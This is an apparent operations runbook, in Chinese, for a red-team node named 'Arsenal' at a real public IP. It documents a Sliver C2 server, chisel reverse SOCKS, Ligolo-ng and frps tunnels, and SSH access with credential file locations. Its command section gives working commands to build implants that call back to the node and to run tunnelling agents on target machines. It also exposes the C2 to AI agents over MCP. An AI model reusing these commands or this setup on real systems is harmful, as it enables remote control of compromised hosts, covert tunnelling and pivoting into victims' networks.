# Arsenal 节点（qingyun · 45.32.52.156）

本节点已从旧业务（luban-bot / postgres / V2bX / nginx / 旧 frps）全面清空，改造为红队演练基础设施节点。
旧数据备份在本地：`C:\Users\88903\Desktop\qingyun-backup-20261226\`（luban_sms.sql、qingyun-configs.tgz）。

## 规格与登录

| 项 | 值 |
|---|---|
| 主机 | `root@45.32.52.156:22`（hostname `qingyun`，Ubuntu 24.04，1C / 955MB / 30G） |
| 登录 | `ssh -i ~/.ssh/id_ed25519 root@45.32.52.156`（已禁用密码登录） |
| 凭证文件 | 服务器 `/opt/arsenal/CREDENTIALS.md`（600）；本地备份 `C:\Users\88903\Desktop\qingyun-backup-20261226\weapon\CREDENTIALS.md` |

## 已部署服务（均为 systemd 开机自启）

| systemd 服务 | 端口 | 说明 |
|---|---|---|
| `arsenal-frps` | 7000/tcp | frps 0.72.1，强 token + 强制 TLS；客户端示例见 CREDENTIALS.md |
| `arsenal-chisel` | 8443/tcp | chisel 1.13.1，TLS + auth，开启 `--reverse --socks5`，支持 `R:1080:socks` 反向代理 |
| `arsenal-sliver` | 8888/tcp、443/tcp | Sliver 1.7.9 C2（mTLS 监听 8888，HTTPS 监听 443），daemon 127.0.0.1:31337 |
| `arsenal-ligolo` | 11601/tcp | Ligolo-ng 0.9.3 proxy（`-selfcert -daemon`） |
| interactsh-server | 待启用 | 二进制 `/opt/arsenal/bin/interactsh-server`，需自有域名 NS 委派后启用（ufw 已放行 53/80） |

二进制目录：`/opt/arsenal/bin/`（frps、chisel、sliver-server、sliver-client、ligolo-proxy、ligolo-agent、interactsh-server）。
Sliver 数据与操作配置：`/root/.sliver`、`/opt/arsenal/sliver/mcp.cfg`、implants 输出目录 `/opt/arsenal/sliver/implants/`。

## 防火墙与沙箱

- ufw 默认拒绝入站，已放行：22、80、443、7000、8443、8888、11601/tcp 与 53/tcp+udp。
- Instabox `work` 沙箱白名单已加入 `45.32.52.156/32`（`sudo /data/hexstrike/allow-target.sh list` 可见），已从 hexstrike 容器实测 443/7000/8443/8888/11601 全部连通。

## 常用操作

```bash
# 服务状态
systemctl status arsenal-frps arsenal-chisel arsenal-sliver arsenal-ligolo --no-pager

# Sliver 控制台（单条命令管道执行）
printf 'jobs\n' | /opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg console

# 生成 implant（注意：1G 内存机器编译会吃掉全部内存导致 OOM，
# 建议在内存 >=2G 的机器用同一 mcp.cfg 连接 31337 后生成，或临时加 swap）
printf 'generate --mtls 45.32.52.156:8888 --os linux --arch amd64 --save /opt/arsenal/sliver/implants/agent\n' \
  | /opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg console

# Sliver MCP（供 DSH / grok 通过 stdio 调用）
/opt/arsenal/bin/sliver-client --config /opt/arsenal/sliver/mcp.cfg mcp

# chisel 客户端（在目标/跳板机上反向开 socks）
chisel client -:<user>:<pass> --fingerprint <fp> https://45.32.52.156:8443 R:1080:socks

# ligolo agent（目标机）
ligolo-agent -connect 45.32.52.156:11601 -ignore-cert
```

## 已知限制

- 1C1G：Sliver 服务空载仅 ~40MB，但在本机执行 `generate`（garble 混淆编译）会打满内存，需改用 2G+ 机器或加 swap。
- 原 `frp.actibot.net` / 云电脑 `wuying-exit` 隧道已随旧 frps 配置清理；如需恢复，在云电脑用新版 frpc + 新 token 重连 45.32.52.156:7000。
- interactsh 未启动：需要把自有域名的 NS 指向本机后再执行 `interactsh-server -d <domain> -ip 45.32.52.156 -t <token>`。